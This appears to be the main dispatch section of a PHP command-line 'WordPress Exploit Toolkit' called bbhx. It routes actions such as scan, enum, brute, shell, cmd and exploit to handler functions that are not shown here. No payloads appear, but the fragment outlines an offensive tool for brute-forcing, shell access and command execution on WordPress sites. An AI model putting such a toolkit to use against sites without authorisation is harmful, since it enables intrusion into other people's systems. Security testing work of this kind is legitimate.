if (!$G['json']) fwrite(STDOUT, col("  bbhx v" . BBHX_VERSION . " :: WordPress Exploit Toolkit\n", 'br') . PHP_EOL);
record('tool', ['name' => 'bbhx', 'version' => BBHX_VERSION]);

try {
    switch ($action) {
        case 'scan':     cmd_scan($h, $opts); break;
        case 'vuln':     cmd_vuln($h, $opts); break;
        case 'enum':     cmd_enum($h, $opts); break;
        case 'brute':    cmd_brute($h, $opts); break;
        case 'shell':    cmd_shell($h, $opts); break;
        case 'cmd':      cmd_cmd($h, $opts); break;
        case 'exploit':  cmd_exploit($h, $opts); break;
        case 'selftest': cmd_selftest(); break;
        default: usage(); exit(1);
    }
} catch (Throwable $e) {
    bad('fatal: ' . $e->getMessage());
    if ($G['debug']) fwrite(STDERR, $e->getTraceAsString() . PHP_EOL);
    exit(1);
}

if ($G['json']) {
    fwrite(STDOUT, json_encode($G['data'], JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE) . PHP_EOL);
}
